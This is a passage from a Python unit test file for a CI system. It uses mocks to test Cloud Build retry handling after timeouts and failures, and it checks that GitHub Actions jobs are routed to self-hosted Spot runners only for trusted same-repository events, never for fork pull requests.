            cb.lane_tags(run_obj.lane, run_obj.payload, run_obj.key) + ["machine-E2_HIGHCPU_8"],
            run_obj.timeout_minutes,
            use_global_pool=True,
        )
        timed_out = as_google_returns(base_body, "g-to-1", "TIMEOUT")
        timed_out["createTime"] = "2026-12-28T00:05:00Z"
        failed_replacement = as_google_returns(base_body, "r-failed-2", "FAILURE")
        failed_replacement["createTime"] = "2026-12-28T00:06:00Z"

        run_obj.build_id = "g-to-1"
        run_obj.region = "global"
        run_obj.poll_region = "global"
        run_obj.regional_machine = "e2-standard-16"
        run_obj.status = "WORKING"
        run_obj.owner_run_id = "301"
        run_obj.attempts = [("submit", dict(timed_out, status="WORKING"))]
        run_obj.attempt_targets = [("global", "E2_HIGHCPU_8")]

        g_api = Mock()
        g_api.region = "global"
        g_api.ongoing.return_value = 10
        g_api.list_builds.return_value = [timed_out]
        g_api.get.return_value = timed_out
        g_api.for_region.side_effect = lambda r: g_api if r == "global" else None

        r_api = Mock()
        r_api.region = "us-central1"
        r_api.pool_machine.return_value = "e2-standard-16"
        r_api.list_builds.return_value = [failed_replacement]
        r_api.for_region.side_effect = lambda r: g_api if r == "global" else r_api

        cb.wait_all(
            [run_obj],
            r_api,
            replace(POLICY, poll_seconds=0, max_infra_retries=1),
            config,
            deadline=time.time() + 60,
            sleep=lambda _: None,
        )
        r_api.create.assert_not_called()
        g_api.create.assert_not_called()
        self.assertEqual(run_obj.build_id, "r-failed-2")
        self.assertEqual(run_obj.status, "FAILURE")
        self.assertEqual(run_obj.action, "fail")
        self.assertEqual(run_obj.attempts[-1][0], "fail")

        # Negative control: a strictly older pre-rerun FAILURE must NOT block retrying an explicit re-run.
        rerun_obj = cb.prepare(
            [cb.Lane("repo-governance")], facts, WORKFLOW, POLICY, "cfg", origin="github", run_id="302", run_attempt="2"
        )[0]
        older_failure = as_google_returns(base_body, "r-old-fail-1", "FAILURE")
        older_failure["createTime"] = "2026-12-28T00:01:00Z"
        rerun_timed_out = as_google_returns(base_body, "g-rerun-to", "TIMEOUT")
        rerun_timed_out["createTime"] = "2026-12-28T00:10:00Z"

        rerun_obj.build_id = "g-rerun-to"
        rerun_obj.region = "global"
        rerun_obj.poll_region = "global"
        rerun_obj.regional_machine = "e2-standard-16"
        rerun_obj.status = "WORKING"
        rerun_obj.owner_run_id = "302"
        rerun_obj.attempts = [("submit", dict(rerun_timed_out, status="WORKING"))]
        rerun_obj.attempt_targets = [("global", "E2_HIGHCPU_8")]

        g_api2 = Mock()
        g_api2.region = "global"
        g_api2.ongoing.return_value = 10
        g_api2.list_builds.return_value = [rerun_timed_out]
        g_api2.get.return_value = rerun_timed_out
        g_api2.for_region.side_effect = lambda r: g_api2 if r == "global" else None

        r_api2 = Mock()
        r_api2.region = "us-central1"
        r_api2.pool_machine.return_value = "e2-standard-16"
        r_api2.list_builds.return_value = [older_failure]
        r_api2.create.return_value = "r-fresh-retry"
        r_api2.get.return_value = {"id": "r-fresh-retry", "status": "SUCCESS"}
        r_api2.for_region.side_effect = lambda r: g_api2 if r == "global" else r_api2

        cb.wait_all(
            [rerun_obj],
            r_api2,
            replace(POLICY, poll_seconds=0, max_infra_retries=1),
            config,
            deadline=time.time() + 60,
            sleep=lambda _: None,
        )
        r_api2.create.assert_called_once()
        self.assertEqual(rerun_obj.build_id, "r-fresh-retry")
        self.assertEqual(rerun_obj.status, "SUCCESS")


class SpotRunnerRouting(unittest.TestCase):
    """Wave B Spot runner routing, fork isolation, rollback, and auto-burst compatibility."""

    SPOT_LABELS = ["self-hosted", "linux", "x64", "ci-spot-c3d8"]
    SPOT_RUNS_ON_EXPR = "${{ fromJSON(needs['preflight-gate'].outputs.linux_runner) }}"
    ROUTED_JOBS = (*POLICY.lanes, "ios-web-export")
    CONTROL_PLANE_JOBS = (
        "preflight-checks",
        "preflight-gate",
        "uat-exact-source",
        "cloudbuild-lanes",
        "ci-status",
    )

    def _eval_linux_runner(
        self,
        *,
        enabled: str = "",
        event_name: str = "pull_request",
        head_repo: str | None = "hushh-labs/hushh-research",
        uat_candidate_sha: str = "",
        production_recovery_sha: str = "",
    ) -> object:
        expr = WORKFLOW["jobs"]["preflight-gate"]["outputs"]["linux_runner"]
        event: dict[str, object] = {}
        if event_name == "pull_request":
            event = {
                "pull_request": {
                    "head": {"repo": None if head_repo is None else {"full_name": head_repo}}
                }
            }
        ctx = {
            "vars": {"CI_SPOT_RUNNERS_ENABLED": enabled} if enabled != "" else {},
            "github": {
                "event_name": event_name,
                "repository": "hushh-labs/hushh-research",
                "event": event,
            },
            "inputs": {
                "uat_candidate_sha": uat_candidate_sha,
                "production_recovery_sha": production_recovery_sha,
            },
        }
        raw_json = gha.render_value(expr, ctx, status=STATUS)
        return gha.render_value(
            self.SPOT_RUNS_ON_EXPR,
            {"needs": {"preflight-gate": {"outputs": {"linux_runner": raw_json}}}},
            status=STATUS,
        )

    def test_heavy_linux_lanes_use_linux_runner_and_control_plane_stays_hosted(self):
        for job_id in self.ROUTED_JOBS:
            self.assertEqual(WORKFLOW["jobs"][job_id]["runs-on"], self.SPOT_RUNS_ON_EXPR, job_id)
        for job_id in self.CONTROL_PLANE_JOBS:
            self.assertEqual(WORKFLOW["jobs"][job_id]["runs-on"], "ubuntu-24.04", job_id)
        self.assertEqual(WORKFLOW["jobs"]["ios-native-check"]["runs-on"], "xcode-27")

    def test_default_and_rollback_route_to_ubuntu_24_04(self):
        for enabled in ("", "false", "0", "TRUE-typo"):
            self.assertEqual(self._eval_linux_runner(enabled=enabled), "ubuntu-24.04", enabled)

    def test_same_repo_trusted_events_route_to_spot_when_enabled(self):
        for event_name in ("pull_request", "merge_group", "push", "workflow_dispatch"):
            self.assertEqual(
                self._eval_linux_runner(enabled="true", event_name=event_name),
                self.SPOT_LABELS,
                event_name,
            )

    def test_fork_pull_requests_and_deleted_forks_never_reach_self_hosted_spot(self):
        for head_repo in ("attacker/hushh-research", "fork-owner/other-repo", "", None):
            self.assertEqual(
                self._eval_linux_runner(
                    enabled="true", event_name="pull_request", head_repo=head_repo
                ),
                "ubuntu-24.04",
                repr(head_repo),
            )

    def test_exact_source_recovery_and_uat_candidate_stay_on_ubuntu_24_04(self):
        self.assertEqual(
            self._eval_linux_runner(
                enabled="true", event_name="workflow_dispatch", uat_candidate_sha="a" * 40
            ),
            "ubuntu-24.04",
        )
        self.assertEqual(
            self._eval_linux_runner(
                enabled="true", event_name="workflow_dispatch", production_recovery_sha="b" * 40
            ),
            "ubuntu-24.04",
        )

    def test_runs_on_is_excluded_from_cloudbuild_referenced_needs_and_idempotency(self):
        for job_id in POLICY.lanes:
            refs = cb.referenced_needs(WORKFLOW["jobs"][job_id])
            self.assertNotIn(("preflight-gate", "linux_runner"), refs, job_id)

    def test_auto_mode_counts_spot_queue_depth_for_cloudbuild_overflow(self):
        now = dt.datetime(2026, 12, 28, 3, 0, tzinfo=dt.timezone.utc)
        spot_jobs = [
            {
                "status": "queued",
                "labels": self.SPOT_LABELS,
                "created_at": "2026-12-28T02:59:10Z",
            }
            for _ in range(4)
        ]
        # Default ubuntu-only prefix ignores spot labels.
        self.assertEqual(cb.queue_stats(spot_jobs, "ubuntu", now), cb.QueueStats(0, 0.0, 0))
        # Spot-enabled multi-prefix counts queued spot jobs so Cloud Build auto bursts cleanly.
        stats = cb.queue_stats(spot_jobs, ("ubuntu", "ci-spot-"), now)
        self.assertEqual(stats, cb.QueueStats(4, 50.0, 0))
        decision = cb.decide_backend(
            "auto",
            event="pull_request",
            fork=False,
            exact_source=False,
            lanes_needed=6,
            auth_ok=True,
            ongoing_builds=0,
            queue=stats,
            policy=POLICY,
        )
        self.assertEqual(decision.backend, "cloudbuild")

        def fake_get(path, token):
            if "status=queued" in path:
                return {"workflow_runs": [{"id": 10}]}
            if "status=in_progress" in path:
                return {"workflow_runs": []}
            return {"jobs": spot_jobs}

        with (
            patch.dict(os.environ, {"CI_SPOT_RUNNERS_ENABLED": "true"}, clear=False),
            patch.object(cb, "github_get", side_effect=fake_get),
        ):
            live_stats = cb.read_queue("owner/repo", "", POLICY)
        self.assertEqual(live_stats.queued_jobs, 4)


if __name__ == "__main__":
    unittest.main()
